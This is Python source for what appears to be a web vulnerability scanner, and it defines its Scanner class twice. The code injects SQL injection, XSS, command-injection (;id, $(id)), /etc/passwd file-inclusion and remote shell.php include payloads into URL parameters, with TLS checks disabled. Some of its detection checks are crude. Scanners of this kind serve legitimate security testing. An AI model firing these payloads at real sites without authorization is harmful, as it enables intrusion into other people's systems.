# ============================================================================
# FILE: frieza/core/scanner.py
# ============================================================================

import requests
import re
import time
import urllib3
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

# Import ALL modules for scanning
from modules.sql_injection import SQLInjection
from modules.xss import XSS
from modules.rce import RCE
from modules.lfi import LFI
from modules.rfi import RFI
from modules.csrf import CSRF
from modules.path_traversal import PathTraversal
from modules.cookie_manipulation import CookieManipulation

# Disable SSL warnings for testing
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class Scanner:
    def __init__(self, urls, timeout=10, delay=0.3, print_func=None):
        """
        Initialize scanner that uses modules for detection.
        
        Args:
            urls: List or dict of URLs to scan
            timeout: Request timeout in seconds
            delay: Delay between requests
            print_func: Function for colored printing
        """
        # Handle both list and dict input
        if isinstance(urls, dict):
            self.urls = urls.get('with_params', []) + urls.get('forms', [])
            if not self.urls:  # If no params/forms, use all
                self.urls = urls.get('all', [])
        elif isinstance(urls, list):
            self.urls = urls
        else:
            self.urls = list(urls)
        
        self.timeout = timeout
        self.delay = delay
        
        # Use colored print function
        if print_func:
            self.print_func = print_func
        else:
            self.print_func = lambda text, color='white': print(text)
        
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
    
    def _make_request(self, url, method='GET', data=None, params=None, headers=None):
        """Make HTTP request with error handling."""
        try:
            time.sleep(self.delay)
            
            if method.upper() == 'GET':
                response = self.session.get(
                    url, 
                    params=params,
                    headers=headers,
                    timeout=self.timeout,
                    allow_redirects=True,
                    verify=False
                )
            else:
                response = self.session.post(
                    url,
                    data=data,
                    params=params,
                    headers=headers,
                    timeout=self.timeout,
                    allow_redirects=True,
                    verify=False
                )
            
            return response
        except requests.exceptions.Timeout:
            self.print_func(f"    ⏱ Timeout for {url}", 'yellow')
            return None
        except requests.exceptions.RequestException as e:
            self.print_func(f"    ✗ Request error: {e}", 'red')
            return None
    
    def _get_injectable_params(self, url):
        """Extract parameters that can be injected."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        return params
    
    def _modify_param(self, url, param_name, payload):
        """Modify a specific parameter with a payload."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if param_name in params:
            params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        modified_url = urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment
        ))
        
        return modified_url
    
    def scan_sql_injection(self, url):
        """
        SQL injection detection using module + enhanced detection.
        """
        self.print_func(f"  🔍 Testing SQL Injection...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'type': None,
            'param': None,
            'payload': None,
            'evidence': None
        }
        
        # First, use the module for quick check
        try:
            sqli_module = SQLInjection(url)
            if not sqli_module.check():
                return findings  # Not vulnerable
        except Exception as e:
            self.print_func(f"    ⚠ Module error: {e}", 'yellow')
        
        # Module detected potential SQLi, now find details
        params = self._get_injectable_params(url)
        if not params:
            return findings
        
        # SQL error patterns
        sql_errors = [
            r"SQL syntax.*?MySQL",
            r"Warning.*?mysql_.*",
            r"PostgreSQL.*?ERROR",
            r"ORA-[0-9][0-9][0-9][0-9]",
            r"Microsoft SQL Server",
            r"Unclosed quotation mark",
            r"syntax error",
            r"SQLSTATE",
            r"mysql_fetch"
        ]
        
        # Test payloads
        payloads = [
            "'",
            "\"",
            "' OR '1'='1",
            "\" OR \"1\"=\"1",
            "') OR ('1'='1",
            "' OR 1=1--",
            "admin'--"
        ]
        
        # Get baseline
        baseline_response = self._make_request(url)
        if not baseline_response:
            return findings
        
        baseline_length = len(baseline_response.text)
        
        # Test each parameter
        for param_name in params.keys():
            for payload in payloads:
                test_url = self._modify_param(url, param_name, payload)
                response = self._make_request(test_url)
                
                if not response:
                    continue
                
                # Check for SQL errors
                for error_pattern in sql_errors:
                    match = re.search(error_pattern, response.text, re.IGNORECASE)
                    if match:
                        findings['vulnerable'] = True
                        findings['type'] = 'Error-based SQLi'
                        findings['param'] = param_name
                        findings['payload'] = payload
                        findings['evidence'] = match.group()[:100]
                        self.print_func(f"    ✓ FOUND SQLi in '{param_name}' parameter!", 'green')
                        return findings
                
                # Boolean-based detection
                content_diff = abs(len(response.text) - baseline_length)
                if content_diff > baseline_length * 0.15:
                    findings['vulnerable'] = True
                    findings['type'] = 'Boolean-based SQLi'
                    findings['param'] = param_name
                    findings['payload'] = payload
                    findings['evidence'] = f"Content change: {content_diff} bytes"
                    self.print_func(f"    ✓ FOUND Boolean SQLi in '{param_name}'!", 'green')
                    return findings
        
        return findings
    
    def scan_xss(self, url):
        """XSS detection using module + enhanced detection."""
        self.print_func(f"  🔍 Testing XSS...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'type': None,
            'param': None,
            'payload': None,
            'context': None
        }
        
        # Use module for quick check
        try:
            xss_module = XSS(url)
            if not xss_module.check():
                return findings
        except Exception as e:
            self.print_func(f"    ⚠ Module error: {e}", 'yellow')
        
        # Module found XSS, get details
        params = self._get_injectable_params(url)
        if not params:
            return findings
        
        payloads = [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "'\"><script>alert(1)</script>",
            "<iframe src=javascript:alert(1)>",
            "<body onload=alert(1)>"
        ]
        
        for param_name in params.keys():
            for payload in payloads:
                test_url = self._modify_param(url, param_name, payload)
                response = self._make_request(test_url)
                
                if not response:
                    continue
                
                if payload in response.text or '<script>' in response.text:
                    findings['vulnerable'] = True
                    findings['type'] = 'Reflected XSS'
                    findings['param'] = param_name
                    findings['payload'] = payload
                    findings['context'] = 'HTML context'
                    self.print_func(f"    ✓ FOUND XSS in '{param_name}' parameter!", 'green')
                    return findings
        
        return findings
    
    def scan_rce(self, url):
        """RCE detection using module + enhanced detection."""
        self.print_func(f"  🔍 Testing RCE...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'param': None,
            'payload': None,
            'evidence': None
        }
        
        # Use module
        try:
            rce_module = RCE(url)
            if not rce_module.check():
                return findings
        except Exception as e:
            self.print_func(f"    ⚠ Module error: {e}", 'yellow')
        
        # Get details
        params = self._get_injectable_params(url)
        if not params:
            return findings
        
        payloads = [
            "id",
            ";id",
            "|id",
            "`id`",
            "$(id)",
            "&&id",
            "||id"
        ]
        
        evidence_pattern = r'uid=\d+'
        
        for param_name in params.keys():
            for payload in payloads:
                test_url = self._modify_param(url, param_name, payload)
                response = self._make_request(test_url)
                
                if not response:
                    continue
                
                if re.search(evidence_pattern, response.text):
                    findings['vulnerable'] = True
                    findings['param'] = param_name
                    findings['payload'] = payload
                    findings['evidence'] = 'Command execution detected'
                    self.print_func(f"    ✓ FOUND RCE in '{param_name}' parameter!", 'green')
                    return findings
        
        return findings
    
    def scan_lfi(self, url):
        """LFI detection using module + enhanced detection."""
        self.print_func(f"  🔍 Testing LFI...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'param': None,
            'payload': None,
            'file_accessed': None
        }
        
        # Use module
        try:
            lfi_module = LFI(url)
            if not lfi_module.check():
                return findings
        except Exception as e:
            self.print_func(f"    ⚠ Module error: {e}", 'yellow')
        
        # Get details
        params = self._get_injectable_params(url)
        if not params:
            return findings
        
        payloads = [
            "../../../../../etc/passwd",
            "../../../../../../etc/passwd",
            "....//....//....//etc/passwd",
            "/etc/passwd",
            "..\\..\\..\\..\\..\\windows\\win.ini"
        ]
        
        evidence = {
            'passwd': r'root:.*:0:0:',
            'win.ini': r'\[fonts\]'
        }
        
        for param_name in params.keys():
            for payload in payloads:
                test_url = self._modify_param(url, param_name, payload)
                response = self._make_request(test_url)
                
                if not response:
                    continue
                
                for file_type, pattern in evidence.items():
                    if re.search(pattern, response.text):
                        findings['vulnerable'] = True
                        findings['param'] = param_name
                        findings['payload'] = payload
                        findings['file_accessed'] = file_type
                        self.print_func(f"    ✓ FOUND LFI in '{param_name}' parameter!", 'green')
                        return findings
        
        return findings
    
    def scan_rfi(self, url):
        """RFI detection using module."""
        self.print_func(f"  🔍 Testing RFI...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'param': None
        }
        
        try:
            rfi_module = RFI(url)
            if rfi_module.check():
                findings['vulnerable'] = True
                self.print_func(f"    ✓ Potential RFI detected!", 'yellow')
        except Exception as e:
            self.print_func(f"    ⚠ Module error: {e}", 'yellow')
        
        return findings
    
    def scan_csrf(self, url):
        """CSRF detection using module."""
        self.print_func(f"  🔍 Testing CSRF...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'token_found': False
        }
        
        try:
            csrf_module = CSRF(url)
            if csrf_module.check():
                findings['vulnerable'] = True
                self.print_func(f"    ⚠ Form without CSRF token found!", 'yellow')
        except Exception as e:
            self.print_func(f"    ⚠ Module error: {e}", 'yellow')
        
        return findings
    
    def scan_path_traversal(self, url):
        """Path traversal using module."""
        self.print_func(f"  🔍 Testing Path Traversal...", 'cyan')
        
        findings = {
            'vulnerable': False
        }
        
        try:
            pt_module = PathTraversal(url)
            if pt_module.check():
                findings['vulnerable'] = True
                self.print_func(f"    ✓ Path traversal detected!", 'green')
        except Exception as e:
            self.print_func(f"    ⚠ Module error: {e}", 'yellow')
        
        return findings
    
    def scan_cookie_manipulation(self, url):
        """Cookie security using module."""
        self.print_func(f"  🔍 Testing Cookie Security...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'issues': []
        }
        
        try:
            cookie_module = CookieManipulation(url)
            response_text = cookie_module.manipulate_cookie('test', 'value')
            
            if 'test=value' in response_text:
                findings['vulnerable'] = True
                findings['issues'].append('Cookie manipulation possible')
                self.print_func(f"    ⚠ Cookie manipulation possible!", 'yellow')
        except Exception as e:
            self.print_func(f"    ⚠ Module error: {e}", 'yellow')
        
        return findings
    
    def scan(self, vulnerabilities):
        """
        Main scanning method using all modules.
        
        Args:
            vulnerabilities: List of vulnerability types to scan or ['all']
        
        Returns:
            dict: Scan results {url: {vuln_type: findings}}
        """
        results = {}
        start_time = time.time()
        
        self.print_func(f"\n{'='*70}", 'magenta')
        self.print_func(f"🔎 Starting Security Scan", 'magenta')
        self.print_func(f"{'='*70}", 'magenta')
        
        total_vulns_found = 0
        
        for url in self.urls:
            self.print_func(f"\n📍 Scanning: {url}", 'cyan')
            results[url] = {}
            
            # Map of scan functions
            scan_functions = {
                'sql_injection': self.scan_sql_injection,
                'xss': self.scan_xss,
                'rce': self.scan_rce,
                'lfi': self.scan_lfi,
                'rfi': self.scan_rfi,
                'csrf': self.scan_csrf,
                'path_traversal': self.scan_path_traversal,
                'cookie_manipulation': self.scan_cookie_manipulation
            }
            
            # Determine which scans to run
            if 'all' in vulnerabilities:
                scans_to_run = scan_functions.items()
            else:
                scans_to_run = [(v, scan_functions[v]) for v in vulnerabilities if v in scan_functions]
            
            # Run scans
            for vuln_name, scan_func in scans_to_run:
                try:
                    finding = scan_func(url)
                    results[url][vuln_name] = finding
                    
                    if isinstance(finding, dict) and finding.get('vulnerable'):
                        total_vulns_found += 1
                except Exception as e:
                    self.print_func(f"    ✗ Error testing {vuln_name}: {e}", 'red')
                    results[url][vuln_name] = {'vulnerable': False, 'error': str(e)}
        
        scan_duration = time.time() - start_time
        
        self.print_func(f"\n{'='*70}", 'green')
        self.print_func(f"✓ Scan Complete!", 'green')
        self.print_func(f"  • Scanned {len(self.urls)} URLs in {scan_duration:.2f} seconds", 'cyan')
        self.print_func(f"  • Found {total_vulns_found} vulnerabilities", 'yellow' if total_vulns_found > 0 else 'green')
        self.print_func(f"{'='*70}\n", 'green')
        
        return results
    
    def close(self):
        """Close session."""
        self.session.close()

class Scanner:
    def __init__(self, urls, timeout=10, delay=0.3, print_func=None):
        """
        Initialize scanner with improved configuration.
        
        Args:
            urls: List or dict of URLs to scan
            timeout: Request timeout in seconds
            delay: Delay between requests
            print_func: Function for colored printing
        """
        # Handle both list and dict input
        if isinstance(urls, dict):
            self.urls = urls.get('with_params', []) + urls.get('forms', [])
            if not self.urls:  # If no params/forms, use all
                self.urls = urls.get('all', [])
        elif isinstance(urls, list):
            self.urls = urls
        else:
            self.urls = list(urls)
        
        self.timeout = timeout
        self.delay = delay
        
        # Use colored print function
        if print_func:
            self.print_func = print_func
        else:
            self.print_func = lambda text, color='white': print(text)
        
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
    
    def _make_request(self, url, method='GET', data=None, params=None, headers=None):
        """Make HTTP request with error handling."""
        try:
            time.sleep(self.delay)
            
            if method.upper() == 'GET':
                response = self.session.get(
                    url, 
                    params=params,
                    headers=headers,
                    timeout=self.timeout,
                    allow_redirects=True,
                    verify=False
                )
            else:
                response = self.session.post(
                    url,
                    data=data,
                    params=params,
                    headers=headers,
                    timeout=self.timeout,
                    allow_redirects=True,
                    verify=False
                )
            
            return response
        except requests.exceptions.Timeout:
            self.print_func(f"    ⏱ Timeout for {url}", 'yellow')
            return None
        except requests.exceptions.RequestException as e:
            self.print_func(f"    ✗ Request error: {e}", 'red')
            return None
    
    def _get_injectable_params(self, url):
        """Extract parameters that can be injected."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        return params
    
    def _modify_param(self, url, param_name, payload):
        """Modify a specific parameter with a payload."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if param_name in params:
            params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        modified_url = urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment
        ))
        
        return modified_url
    
    def scan_sql_injection(self, url):
        """Advanced SQL injection detection."""
        self.print_func(f"  🔍 Testing SQL Injection...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'type': None,
            'param': None,
            'payload': None,
            'evidence': None
        }
        
        params = self._get_injectable_params(url)
        if not params:
            return findings
        
        # SQL error patterns
        sql_errors = [
            r"SQL syntax.*?MySQL",
            r"Warning.*?mysql_.*",
            r"PostgreSQL.*?ERROR",
            r"ORA-[0-9][0-9][0-9][0-9]",
            r"Microsoft SQL Server",
            r"Unclosed quotation mark",
            r"syntax error",
            r"SQLSTATE",
            r"mysql_fetch"
        ]
        
        # Test payloads
        payloads = [
            "'",
            "\"",
            "' OR '1'='1",
            "\" OR \"1\"=\"1",
            "') OR ('1'='1",
            "' OR 1=1--",
            "admin'--"
        ]
        
        # Get baseline
        baseline_response = self._make_request(url)
        if not baseline_response:
            return findings
        
        baseline_length = len(baseline_response.text)
        
        # Test each parameter
        for param_name in params.keys():
            for payload in payloads:
                test_url = self._modify_param(url, param_name, payload)
                response = self._make_request(test_url)
                
                if not response:
                    continue
                
                # Check for SQL errors
                for error_pattern in sql_errors:
                    match = re.search(error_pattern, response.text, re.IGNORECASE)
                    if match:
                        findings['vulnerable'] = True
                        findings['type'] = 'Error-based SQLi'
                        findings['param'] = param_name
                        findings['payload'] = payload
                        findings['evidence'] = match.group()[:100]
                        self.print_func(f"    ✓ FOUND SQLi in '{param_name}' parameter!", 'green')
                        return findings
                
                # Boolean-based detection
                content_diff = abs(len(response.text) - baseline_length)
                if content_diff > baseline_length * 0.15:
                    findings['vulnerable'] = True
                    findings['type'] = 'Boolean-based SQLi'
                    findings['param'] = param_name
                    findings['payload'] = payload
                    findings['evidence'] = f"Content change: {content_diff} bytes"
                    self.print_func(f"    ✓ FOUND Boolean SQLi in '{param_name}'!", 'green')
                    return findings
        
        return findings
    
    def scan_xss(self, url):
        """Advanced XSS detection."""
        self.print_func(f"  🔍 Testing XSS...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'type': None,
            'param': None,
            'payload': None,
            'context': None
        }
        
        params = self._get_injectable_params(url)
        if not params:
            return findings
        
        payloads = [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "'\"><script>alert(1)</script>",
            "<iframe src=javascript:alert(1)>",
            "<body onload=alert(1)>"
        ]
        
        for param_name in params.keys():
            for payload in payloads:
                test_url = self._modify_param(url, param_name, payload)
                response = self._make_request(test_url)
                
                if not response:
                    continue
                
                if payload in response.text or '<script>' in response.text:
                    findings['vulnerable'] = True
                    findings['type'] = 'Reflected XSS'
                    findings['param'] = param_name
                    findings['payload'] = payload
                    findings['context'] = 'HTML context'
                    self.print_func(f"    ✓ FOUND XSS in '{param_name}' parameter!", 'green')
                    return findings
        
        return findings
    
    def scan_rce(self, url):
        """RCE detection."""
        self.print_func(f"  🔍 Testing RCE...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'param': None,
            'payload': None,
            'evidence': None
        }
        
        params = self._get_injectable_params(url)
        if not params:
            return findings
        
        # Command payloads
        payloads = [
            "id",
            ";id",
            "|id",
            "`id`",
            "$(id)",
            "&&id",
            "||id"
        ]
        
        evidence_pattern = r'uid=\d+'
        
        for param_name in params.keys():
            for payload in payloads:
                test_url = self._modify_param(url, param_name, payload)
                response = self._make_request(test_url)
                
                if not response:
                    continue
                
                if re.search(evidence_pattern, response.text):
                    findings['vulnerable'] = True
                    findings['param'] = param_name
                    findings['payload'] = payload
                    findings['evidence'] = 'Command execution detected'
                    self.print_func(f"    ✓ FOUND RCE in '{param_name}' parameter!", 'green')
                    return findings
        
        return findings
    
    def scan_lfi(self, url):
        """LFI detection."""
        self.print_func(f"  🔍 Testing LFI...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'param': None,
            'payload': None,
            'file_accessed': None
        }
        
        params = self._get_injectable_params(url)
        if not params:
            return findings
        
        payloads = [
            "../../../../../etc/passwd",
            "../../../../../../etc/passwd",
            "....//....//....//etc/passwd",
            "/etc/passwd",
            "..\\..\\..\\..\\..\\windows\\win.ini"
        ]
        
        evidence = {
            'passwd': r'root:.*:0:0:',
            'win.ini': r'\[fonts\]'
        }
        
        for param_name in params.keys():
            for payload in payloads:
                test_url = self._modify_param(url, param_name, payload)
                response = self._make_request(test_url)
                
                if not response:
                    continue
                
                for file_type, pattern in evidence.items():
                    if re.search(pattern, response.text):
                        findings['vulnerable'] = True
                        findings['param'] = param_name
                        findings['payload'] = payload
                        findings['file_accessed'] = file_type
                        self.print_func(f"    ✓ FOUND LFI in '{param_name}' parameter!", 'green')
                        return findings
        
        return findings
    
    def scan_rfi(self, url):
        """RFI detection."""
        self.print_func(f"  🔍 Testing RFI...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'param': None
        }
        
        params = self._get_injectable_params(url)
        if not params:
            return findings
        
        # Simple RFI check
        payload = "http://example.com/shell.php"
        
        for param_name in params.keys():
            test_url = self._modify_param(url, param_name, payload)
            response = self._make_request(test_url)
            
            if response and 'example.com' in response.text:
                findings['vulnerable'] = True
                findings['param'] = param_name
                self.print_func(f"    ✓ Potential RFI in '{param_name}'!", 'yellow')
                return findings
        
        return findings
    
    def scan_csrf(self, url):
        """CSRF detection."""
        self.print_func(f"  🔍 Testing CSRF...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'token_found': False
        }
        
        response = self._make_request(url)
        if not response:
            return findings
        
        csrf_tokens = ['csrf', '_token', 'token', 'authenticity_token']
        
        try:
            from bs4 import BeautifulSoup
            soup = BeautifulSoup(response.text, 'html.parser')
            
            forms = soup.find_all('form', method=re.compile('post', re.I))
            
            for form in forms:
                has_token = False
                for token_name in csrf_tokens:
                    if form.find('input', {'name': re.compile(token_name, re.I)}):
                        has_token = True
                        findings['token_found'] = True
                        break
                
                if not has_token:
                    findings['vulnerable'] = True
                    self.print_func(f"    ⚠ Form without CSRF token found!", 'yellow')
                    return findings
        except:
            pass
        
        return findings
    
    def scan_path_traversal(self, url):
        """Path traversal (same as LFI)."""
        return self.scan_lfi(url)
    
    def scan_cookie_manipulation(self, url):
        """Cookie security testing."""
        self.print_func(f"  🔍 Testing Cookie Security...", 'cyan')
        
        findings = {
            'vulnerable': False,
            'issues': []
        }
        
        response = self._make_request(url)
        if not response:
            return findings
        
        for cookie in response.cookies:
            if not cookie.has_nonstandard_attr('HttpOnly'):
                findings['issues'].append(f"Cookie '{cookie.name}' missing HttpOnly")
                findings['vulnerable'] = True
            
            if urlparse(url).scheme == 'https' and not cookie.secure:
                findings['issues'].append(f"Cookie '{cookie.name}' missing Secure flag")
                findings['vulnerable'] = True
        
        if findings['vulnerable']:
            self.print_func(f"    ⚠ Found {len(findings['issues'])} cookie issues!", 'yellow')
        
        return findings
    
    def scan(self, vulnerabilities):
        """
        Main scanning method.
        
        Args:
            vulnerabilities: List of vulnerability types to scan or ['all']
        
        Returns:
            dict: Scan results {url: {vuln_type: findings}}
        """
        results = {}
        start_time = time.time()
        
        self.print_func(f"\n{'='*70}", 'magenta')
        self.print_func(f"🔎 Starting Security Scan", 'magenta')
        self.print_func(f"{'='*70}", 'magenta')
        
        total_vulns_found = 0
        
        for url in self.urls:
            self.print_func(f"\n📍 Scanning: {url}", 'cyan')
            results[url] = {}
            
            scan_functions = {
                'sql_injection': self.scan_sql_injection,
                'xss': self.scan_xss,
                'rce': self.scan_rce,
                'lfi': self.scan_lfi,
                'rfi': self.scan_rfi,
                'csrf': self.scan_csrf,
                'path_traversal': self.scan_path_traversal,
                'cookie_manipulation': self.scan_cookie_manipulation
            }
            
            # Determine which scans to run
            if 'all' in vulnerabilities:
                scans_to_run = scan_functions.items()
            else:
                scans_to_run = [(v, scan_functions[v]) for v in vulnerabilities if v in scan_functions]
            
            # Run scans
            for vuln_name, scan_func in scans_to_run:
                try:
                    finding = scan_func(url)
                    results[url][vuln_name] = finding
                    
                    if isinstance(finding, dict) and finding.get('vulnerable'):
                        total_vulns_found += 1
                except Exception as e:
                    self.print_func(f"    ✗ Error testing {vuln_name}: {e}", 'red')
                    results[url][vuln_name] = {'vulnerable': False, 'error': str(e)}
        
        scan_duration = time.time() - start_time
        
        self.print_func(f"\n{'='*70}", 'green')
        self.print_func(f"✓ Scan Complete!", 'green')
        self.print_func(f"  • Scanned {len(self.urls)} URLs in {scan_duration:.2f} seconds", 'cyan')
        self.print_func(f"  • Found {total_vulns_found} vulnerabilities", 'yellow' if total_vulns_found > 0 else 'green')
        self.print_func(f"{'='*70}\n", 'green')
        
        return results
    
    def close(self):
        """Close session."""
        self.session.close()